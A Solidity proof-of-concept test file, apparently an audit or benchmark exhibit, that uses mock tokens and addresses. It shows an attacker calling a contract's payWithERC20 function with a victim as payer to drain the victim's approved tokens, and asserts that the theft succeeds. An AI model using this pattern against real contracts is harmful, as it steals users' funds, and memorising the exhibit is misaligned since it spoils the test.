// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L03_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _setupPayment();

        mockToken.mint(victim, COST);

        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), COST, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim should be drained");
        assertEq(mockToken.balanceOf(attacker), COST, "attacker should receive victim funds");
    }
}
